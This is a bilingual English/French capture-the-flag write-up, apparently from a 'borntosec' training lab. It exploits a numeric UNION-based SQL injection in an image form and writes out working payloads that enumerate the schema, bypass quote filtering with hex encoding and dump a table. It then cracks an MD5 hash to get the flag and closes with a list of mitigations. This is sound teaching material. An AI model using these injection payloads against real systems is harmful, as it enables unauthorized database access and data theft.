It seems to be the same vulnerability as in the MembersForm.
Let's look for what might be interesting.
The form is vulnerable to numeric SQL injection:

The server accepts UNION queries, so we can extract data via a UNION-based injection.
SELECT _ FROM images WHERE id = [YOUR_QUERY]
Example:
SELECT _ FROM images WHERE id = 1 UNION SELECT 1, group_concat(table_name) FROM information_schema.tables WHERE table_schema = database()

Let's start by listing all the tables in the database:

- 1 UNION SELECT 1, group_concat(table_name) FROM information_schema.tables WHERE table_schema = database()
  -> list_images

Now that we know there's only one table, let's list all the columns in the table:

- 1 UNION SELECT 1, group_concat(column_name) FROM information_schema.columns WHERE table_name = 'list_images'
  -> No return! So we'll retry but by converting 'list_images' to hexadecimal.

We encode 'list_images' in hexadecimal because the server filters or blocks certain characters (like quotes, spaces, or explicit table names). This allows us to bypass the issue!
But here we are using a filter with WHERE..., and since we are in a query that originally expects a number (photo ID), encoding is necessary. Without filtering, we can keep the string!
We bypass these filters because the server interprets hexadecimal as a binary value, not as a string.
Additionally, if the table name contains special characters or spaces, hexadecimal avoids SQL syntax errors.
Encoding differs depending on the database.

Get the DB version:

- 1 UNION SELECT 1, version()
  -> 5.5.64-MariaDB-1ubuntu0.14.04.1

Convert to the correct hexadecimal format:
Here, we add the prefix 0x so that MariaDB/MySQL interprets the value as hexadecimal.

Tool ->

- echo -n "list_images" | xxd -p | tr -d '\n' | sed 's/^/0x/'
  -> 0x6c6973745f696d61676573

We retry with the transformed query:

- 1 UNION SELECT 1, group_concat(column_name) FROM information_schema.columns WHERE table_name = 0x6c6973745f696d61676573
  -> Youuuuuppiiii... --> id, url, title, comment

Now we know the column names, let's see what we find.

- 1 UNION ALL SELECT 1, group_concat(id, 0x3a, url, 0x3a, title, 0x3a, comment, 0x0a) FROM list_images
  0x3a -> :
  0x0a -> \n
  -> We see some very interesting info for ID 5!

We display only the info for ID = 5:

- 1 UNION ALL SELECT 1, concat(id, 0x0a, url, 0x0a, title, 0x0a, comment) FROM list_images WHERE id = 5
  -> Title: 5
  borntosec.ddns.net/images.png
  Hack me ?
  If you read this just use this md5 decode lowercase then sha256 to win this flag ! : 1928e8083cf461a51303633093573c46

Or just the comments:

- 1 UNION ALL SELECT 1, group_concat(comment, 0x0a) FROM list_images
  -> Title: An image about the NSA !
  , There is a number..
  , Google it !
  , Earth!
  , If you read this just use this md5 decode lowercase then sha256 to win this flag ! : 1928e8083cf461a51303633093573c46

So, same process as before to decrypt this MD5:

https://md5.gromweb.com
-> albatroz

SHA256 of albatroz:

- echo -n "albatroz" | sha256sum
  -> Flag: f2a29020ef3132e01dd61df97fd33ec8d7fcd1388cc9601e7db691d17d4d6188

-
- --> How to Patch or Prevent Numeric SQL Injection Vulnerabilities

1. Use Prepared Statements
   Replace dynamic SQL with parameterized queries to separate data from commands.

2. Input Validation
   Ensure inputs are numeric if the query expects a number (e.g., id).
   Reject non-numeric or malformed inputs.

3. Least Privilege Principle
   Restrict database user permissions to minimize damage from potential injections.

4. Escape Special Characters
   Use functions like mysqli_real_escape_string() to escape inputs in SQL queries.

5. Use ORM Frameworks
   Leverage ORMs (e.g., SQLAlchemy, Eloquent) to abstract and secure database interactions.

6. Implement Web Application Firewalls (WAF)
   Deploy a WAF to detect and block SQL injection attempts.

7. Disable Detailed Error Messages
   Avoid exposing database errors to users; log them server-side instead.

8. Regularly Update Software
   Keep databases, frameworks, and libraries up to date to patch known vulnerabilities.

9. Use Stored Procedures
   Encapsulate SQL logic in stored procedures to limit direct query exposure.

10. Monitor and Log Suspicious Activity
    Track unusual query patterns and log potential injection attempts.

-

- - - - - - - - - - - - - - - - - - - - [ Fr ] - - - - - - - - - - - - - - - - - - - -

-

Il semblerait que ce soit la meme faille que pour le MembersForm
Alors cherchons ce qui peut etre interessant.

Le formulaire est vulnérable à une injection SQL numérique:

- Le serveur accepte les requêtes UNION, on peut donc extraire des donnees via une injection UNION-based.
  SELECT \* FROM images WHERE id = [TA_REQUETE]
  ex:
- SELECT \* FROM images WHERE id = 1 UNION SELECT 1, group_concat(table_name) FROM information_schema.tables WHERE table_schema = database()

On va commencer par lister toutes les tables dans la base

- 1 UNION SELECT 1, group_concat(table_name) FROM information_schema.tables WHERE table_schema = database()
  -> list_images

Maintenant quon sait qu'il n'y a qu'une table on va lister toutes les colonnes de la table:

- 1 UNION SELECT 1, group_concat(column_name) FROM information_schema.columns WHERE table_name = 'list_images'
  -> Aucun retour ! on va donc retester mais en transformant 'list_images' en hexadecimal

Encoder list_images en hexadécimal car le serveur filtre ou bloque certains char (comme les guillemets, les espaces, ou les noms de tables explicites). Cela permet donc de contourner le Pb !
Mais ici nous utilisons un filtrage avec WHERE ... , etant dans une requette qui attend a la base un nombre (Id de la photo) l'encodage esty necessaire. Hors filtrage on peut garder la string!
On contournes ces filtres car le serveur interprete l’hexadécimal comme une valeur binaire, pas comme une string.
De plus, si le nom de la table contient des caractères spéciaux ou des espaces, l’hexadécimal permet d’éviter les erreurs de syntaxe SQL.
En fonction de la DB l'encodage est different.

- 1 UNION SELECT 1, version()
  -> 5.5.64-MariaDB-1ubuntu0.14.04.1

Convertir sous le bon format Hexadecimal:
ici ajout du prefix 0x pour que MariaDB/MySQL interprete bien la value comme hexadeciaml.

- outils -> echo -n "list_images" | xxd -p | tr -d '\n' | sed 's/^/0x/'
  -> 0x6c6973745f696d61676573

On reteste avec la requete transforme:

- 1 UNION SELECT 1, group_concat(column_name) FROM information_schema.columns WHERE table_name = 0x6c6973745f696d61676573
  -> Youhouuuu... --> id,url,title,comment

On connait maintenant le nom des colonnes et on va regarder ce quon trouve.

- 1 UNION ALL SELECT 1, group_concat(id, 0x3a, url, 0x3a, title, 0x3a, comment, 0x0a) FROM list_images
  0x3a -> ':'
  0x0a -> '\n'
  -> On voit une info tres interessante pour l'id 5 !

On affiche uniquement les infos pour l'ID = 5:

- 1 UNION ALL SELECT 1, concat(id, 0x0a, url, 0x0a, title, 0x0a, comment) FROM list_images WHERE id = 5
  -> Title: 5
  borntosec.ddns.net/images.png
  Hack me ?
  If you read this just use this md5 decode lowercase then sha256 to win this flag ! : 1928e8083cf461a51303633093573c46

OU uniquement les comments:

- 1 UNION ALL SELECT 1, group_concat(comment, 0x0a) FROM list_images
  -> Title: An image about the NSA !
  ,There is a number..
  ,Google it !
  ,Earth!
  ,If you read this just use this md5 decode lowercase then sha256 to win this flag ! : 1928e8083cf461a51303633093573c46

Donc meme procede que precedement pour decripter ce md5:

- https://md5.gromweb.com
  -> albatroz

sha256 de albatroz:

- echo -n "albatroz" | sha256sum
  -> Flag: f2a29020ef3132e01dd61df97fd33ec8d7fcd1388cc9601e7db691d17d4d6188 -

-
- --> Comment Corriger ou Éviter les Vulnérabilités d'Injection SQL Numérique

1. Utiliser des Requêtes Préparées
   Remplacer les requêtes SQL dynamiques par des requêtes paramétrées pour séparer les données des commandes.

2. Valider les Entrées
   Vérifier que les entrées sont numériques si la requête attend un nombre (ex. : id).
   Rejeter les entrées non numériques ou malformées.

3. Principe du Moindre Privilège
   Limiter les permissions de l’utilisateur de la base de données pour réduire les risques en cas d’injection.

4. Échapper les Caractères Spéciaux
   Utiliser des fonctions comme mysqli_real_escape_string() pour échapper les entrées dans les requêtes SQL.

5. Utiliser des Frameworks ORM
   Exploiter des ORM (ex. : SQLAlchemy, Eloquent) pour abstraire et sécuriser les interactions avec la base de données.

6. Déployer un Pare-feu Applicatif (WAF)
   Utiliser un WAF pour détecter et bloquer les tentatives d’injection SQL.

7. Désactiver les Messages d’Erreur Détaillés
   Éviter d’exposer les erreurs de la base de données aux utilisateurs ; les journaliser côté serveur à la place.

8. Mettre à Jour Régulièrement les Logiciels
   Maintenir les bases de données, frameworks et bibliothèques à jour pour corriger les vulnérabilités connues.

9. Utiliser des Procédures Stockées
   Encapsuler la logique SQL dans des procédures stockées pour limiter l’exposition directe des requêtes.

10. Surveiller et Journaliser les Activités Suspectes (Logs / Alertes)
    Suivre les schémas de requêtes inhabituels et journaliser les tentatives d’injection potentielles.
